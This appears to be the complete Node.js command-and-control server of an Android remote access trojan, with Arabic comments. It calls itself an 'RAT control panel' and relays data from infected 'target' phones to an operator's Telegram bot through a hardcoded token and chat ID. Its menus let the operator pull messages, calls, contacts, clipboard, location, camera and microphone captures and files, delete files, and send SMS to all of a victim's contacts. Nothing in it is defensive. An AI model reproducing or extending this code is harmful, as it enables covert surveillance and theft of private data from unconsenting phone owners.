// استيراد المكتبات المطلوبة
const express = require('express');
const webSocket = require('ws');
const http = require('http');
const telegramBot = require('node-telegram-bot-api');
const uuid4 = require('uuid');
const multer = require('multer');
const bodyParser = require('body-parser');
const axios = require('axios');

// إعدادات التكوين
const token = '8548802918:AAGyJkr9Bi1hz8sHB00kgFXL7RMYW-4CUpg';
const id = '5744742601';
const address = 'https://www.google.com';

// تهيئة التطبيقات
const app = express();
const appServer = http.createServer(app);
const appSocket = new webSocket.Server({ server: appServer });
const appBot = new telegramBot(token, { polling: true });
const appClients = new Map();

// إعدادات الوسائط
const upload = multer();
app.use(bodyParser.json());

// متغيرات مؤقتة
let currentUuid = '';
let currentNumber = '';
let currentTitle = '';

// ====================== مسارات HTTP ======================

// المسار الرئيسي
app.get('/', function (req, res) {
    res.send('<h1 align="center">✅ تم رفع السيرفر بنجاح</h1>');
});

// رفع ملف
app.post("/uploadFile", upload.single('file'), (req, res) => {
    const name = req.file.originalname;
    appBot.sendDocument(id, req.file.buffer, {
        caption: `📱 رسالة من جهاز <b>${req.headers.model}</b>`,
        parse_mode: "HTML"
    }, {
        filename: name,
        contentType: 'application/txt',
    });
    res.send('');
});

// رفع نص
app.post("/uploadText", (req, res) => {
    appBot.sendMessage(id, `📱 رسالة من جهاز <b>${req.headers.model}</b>\n\n${req.body['text']}`, { parse_mode: "HTML" });
    res.send('');
});

// رفع الموقع
app.post("/uploadLocation", (req, res) => {
    appBot.sendLocation(id, req.body['lat'], req.body['lon']);
    appBot.sendMessage(id, `📍 موقع من جهاز <b>${req.headers.model}</b>`, { parse_mode: "HTML" });
    res.send('');
});

// ====================== WebSocket ======================

appSocket.on('connection', (ws, req) => {
    const uuid = uuid4.v4();
    const model = req.headers.model;
    const battery = req.headers.battery;
    const version = req.headers.version;
    const brightness = req.headers.brightness;
    const provider = req.headers.provider;

    // تخزين معلومات الجهاز
    ws.uuid = uuid;
    appClients.set(uuid, {
        model: model,
        battery: battery,
        version: version,
        brightness: brightness,
        provider: provider
    });

    // إرسال إشعار اتصال جديد
    appBot.sendMessage(id,
        `🟢 جهاز جديد متصل\n\n` +
        `• طراز الجهاز: <b>${model}</b>\n` +
        `• مستوى البطارية: <b>${battery}</b>\n` +
        `• إصدار أندرويد: <b>${version}</b>\n` +
        `• سطوع الشاشة: <b>${brightness}</b>\n` +
        `• مزود الخدمة: <b>${provider}</b>`,
        { parse_mode: "HTML" }
    );

    // التعامل مع فصل الاتصال
    ws.on('close', function () {
        appBot.sendMessage(id,
            `🔴 تم فصل الجهاز\n\n` +
            `• طراز الجهاز: <b>${model}</b>\n` +
            `• مستوى البطارية: <b>${battery}</b>\n` +
            `• إصدار أندرويد: <b>${version}</b>\n` +
            `• سطوع الشاشة: <b>${brightness}</b>\n` +
            `• مزود الخدمة: <b>${provider}</b>`,
            { parse_mode: "HTML" }
        );
        appClients.delete(ws.uuid);
    });
});

// ====================== معالجة رسائل البوت ======================

appBot.on('message', (message) => {
    const chatId = message.chat.id;

    // التحقق من الصلاحيات
    if (id != chatId) {
        appBot.sendMessage(id, '⛔ تم رفض الإذن');
        return;
    }

    // معالجة ردود الرسائل
    if (message.reply_to_message) {
        handleReplyMessages(message);
        return;
    }

    // معالجة الأوامر النصية
    handleTextCommands(message);
});

// ====================== معالجة استعلامات Callback ======================

appBot.on("callback_query", (callbackQuery) => {
    const msg = callbackQuery.message;
    const data = callbackQuery.data;
    const command = data.split(':')[0];
    const uuid = data.split(':')[1];

    // اختيار الجهاز
    if (command == 'device') {
        showDeviceCommands(uuid, msg);
        return;
    }

    // تنفيذ الأوامر المختلفة
    executeDeviceCommand(command, uuid, msg);
});

// ====================== الوظائف المساعدة ======================

// معالجة ردود الرسائل
function handleReplyMessages(message) {
    const replyText = message.reply_to_message.text;

    if (replyText.includes('الرجاء الرد على الرقم الذي تريد إرسال الرسالة إليه')) {
        currentNumber = message.text;
        appBot.sendMessage(id,
            '✅ ممتاز، الآن أدخل الرسالة التي تريد إرسالها إلى هذا الرقم\n\n' +
            '• كن حذرًا أن الرسالة لن تُرسل إذا كان عدد الأحرف في رسالتك أكثر من المسموح',
            { reply_markup: { force_reply: true } }
        );
    }

    // ... باقي معالجة الردود (يمكن تنظيمها في دوال منفصلة)
}

// معالجة الأوامر النصية
function handleTextCommands(message) {
    switch (message.text) {
        case '/start':
            sendWelcomeMessage();
            break;
        case 'الأجهزة المتصلة':
            showConnectedDevices();
            break;
        case 'تنفيذ أمر':
            showExecuteCommand();
            break;
        default:
            // يمكن إضافة أوامر إضافية هنا
            break;
    }
}

// عرض أوامر الجهاز
function showDeviceCommands(uuid, msg) {
    appBot.editMessageText(`⚙️ اختر الأمر للجهاز: <b>${appClients.get(uuid).model}</b>`, {
        chat_id: id,
        message_id: msg.message_id,
        reply_markup: {
            inline_keyboard: [
                [
                    { text: '📱 التطبيقات', callback_data: `apps:${uuid}` },
                    { text: '📊 معلومات الجهاز', callback_data: `device_info:${uuid}` }
                ],
                [
                    { text: '📁 الحصول على ملف', callback_data: `file:${uuid}` },
                    { text: '🗑️ حذف ملف', callback_data: `delete_file:${uuid}` }
                ],
                [
                    { text: '📋 الحافظة', callback_data: `clipboard:${uuid}` },
                    { text: '🎤 الميكروفون', callback_data: `microphone:${uuid}` },
                ],
                [
                    { text: '📷 الكاميرا الرئيسية', callback_data: `camera_main:${uuid}` },
                    { text: '🤳 كاميرا السيلفي', callback_data: `camera_selfie:${uuid}` }
                ],
                [
                    { text: '📍 الموقع', callback_data: `location:${uuid}` },
                    { text: '💬 رسالة عائمة', callback_data: `toast:${uuid}` }
                ],
                [
                    { text: '📞 المكالمات', callback_data: `calls:${uuid}` },
                    { text: '👥 جهات الاتصال', callback_data: `contacts:${uuid}` }
                ],
                [
                    { text: '📳 الاهتزاز', callback_data: `vibrate:${uuid}` },
                    { text: '🔔 عرض إشعار', callback_data: `show_notification:${uuid}` }
                ],
                [
                    { text: '💬 الرسائل', callback_data: `messages:${uuid}` },
                    { text: '📤 إرسال رسالة', callback_data: `send_message:${uuid}` }
                ],
                [
                    { text: '🎵 تشغيل صوت', callback_data: `play_audio:${uuid}` },
                    { text: '⏹️ إيقاف الصوت', callback_data: `stop_audio:${uuid}` },
                ],
                [
                    {
                        text: '📨 إرسال رسالة لجميع جهات الاتصال',
                        callback_data: `send_message_to_all:${uuid}`
                    }
                ],
            ]
        },
        parse_mode: "HTML"
    });
}

// تنفيذ أمر على الجهاز
function executeDeviceCommand(command, uuid, msg) {
    const commands = {
        'calls': 'المكالمات',
        'contacts': 'جهات الاتصال',
        'messages': 'الرسائل',
        'apps': 'التطبيقات',
        'device_info': 'معلومات الجهاز',
        'clipboard': 'الحافظة',
        'camera_main': 'الكاميرا الرئيسية',
        'camera_selfie': 'كاميرا السيلفي',
        'location': 'الموقع',
        'vibrate': 'الاهتزاز',
        'stop_audio': 'إيقاف الصوت'
    };

    if (commands[command]) {
        sendCommandToDevice(uuid, command, msg);
    } else if (command === 'send_message') {
        handleSendMessage(uuid, msg);
    } else if (command === 'send_message_to_all') {
        handleSendMessageToAll(uuid, msg);
    }
    // ... باقي الأوامر
}

// إرسال أمر إلى الجهاز
function sendCommandToDevice(uuid, command, msg) {
    appSocket.clients.forEach(function each(ws) {
        if (ws.uuid == uuid) {
            ws.send(command);
        }
    });

    appBot.deleteMessage(id, msg.message_id);
    appBot.sendMessage(id,
        '🔄 طلبك قيد المعالجة\n\n' +
        '• ستتلقى استجابة في اللحظات القليلة القادمة',
        {
            parse_mode: "HTML",
            "reply_markup": {
                "keyboard": [["الأجهزة المتصلة"], ["تنفيذ أمر"]],
                "resize_keyboard": true
            }
        }
    );
}

// إرسال رسالة ترحيبية
function sendWelcomeMessage() {
    appBot.sendMessage(id,
        'مرحبًا بك في لوحة تحكم RAT\n\n' +
        '• إذا كان التطبيق مثبتًا على الجهاز المستهدف، انتظر الاتصال\n\n' +
        '• عندما تستلم رسالة الاتصال، فهذا يعني أن الجهاز المستهدف متصل وجاهز لتلقي الأوامر\n\n' +
        '• انقر على زر الأمر واختر الجهاز المطلوب ثم اختر الأمر المناسب من بين الأوامر المتاحة\n\n' +
        '• إذا واجهت أي مشكلة في البوت، أرسل أمر /start',
        {
            parse_mode: "HTML",
            "reply_markup": {
                "keyboard": [["الأجهزة المتصلة"], ["تنفيذ أمر"]],
                "resize_keyboard": true
            }
        }
    );
}

// عرض الأجهزة المتصلة
function showConnectedDevices() {
    if (appClients.size == 0) {
        appBot.sendMessage(id,
            '⚠️ لا توجد أجهزة متصلة\n\n' +
            '• تأكد من تثبيت التطبيق على الجهاز المستهدف'
        );
    } else {
        let text = '📋 قائمة الأجهزة المتصلة:\n\n';
        appClients.forEach(function (value, key, map) {
            text += `• طراز الجهاز: <b>${value.model}</b>\n` +
                `• مستوى البطارية: <b>${value.battery}</b>\n` +
                `• إصدار أندرويد: <b>${value.version}</b>\n` +
                `• سطوع الشاشة: <b>${value.brightness}</b>\n` +
                `• مزود الخدمة: <b>${value.provider}</b>\n\n`;
        });
        appBot.sendMessage(id, text, { parse_mode: "HTML" });
    }
}

// عرض أوامر التنفيذ
function showExecuteCommand() {
    if (appClients.size == 0) {
        appBot.sendMessage(id,
            '⚠️ لا توجد أجهزة متصلة\n\n' +
            '• تأكد من تثبيت التطبيق على الجهاز المستهدف'
        );
    } else {
        const deviceListKeyboard = [];
        appClients.forEach(function (value, key, map) {
            deviceListKeyboard.push([{
                text: value.model,
                callback_data: 'device:' + key
            }]);
        });
        appBot.sendMessage(id, '🔧 اختر الجهاز لتنفيذ الأمر', {
            "reply_markup": {
                "inline_keyboard": deviceListKeyboard,
            },
        });
    }
}

// معالجة إرسال رسالة
function handleSendMessage(uuid, msg) {
    appBot.deleteMessage(id, msg.message_id);
    appBot.sendMessage(id,
        'الرجاء الرد على الرقم الذي تريد إرسال الرسالة إليه\n\n' +
        '• إذا كنت تريد إرسال رسالة إلى أرقام محلية، يمكنك إدخال الرقم مع صفر في البداية، وإلا فأدخل الرقم مع رمز الدولة',
        { reply_markup: { force_reply: true } }
    );
    currentUuid = uuid;
}

// ====================== الإشعارات والبينج ======================

// إرسال بينج دوري
setInterval(function () {
    // إرسال بينج لجميع العملاء
    appSocket.clients.forEach(function each(ws) {
        ws.send('ping');
    });

    // إرسال طلب HTTP للحفاظ على الاتصال
    try {
        axios.get(address).then(r => "");
    } catch (e) {
        console.log('❌ خطأ في إرسال طلب HTTP');
    }
}, 5000);

// تشغيل السيرفر
appServer.listen(process.env.PORT || 8999, () => {
    console.log('✅ السيرفر يعمل على المنفذ: ' + (process.env.PORT || 8999));
});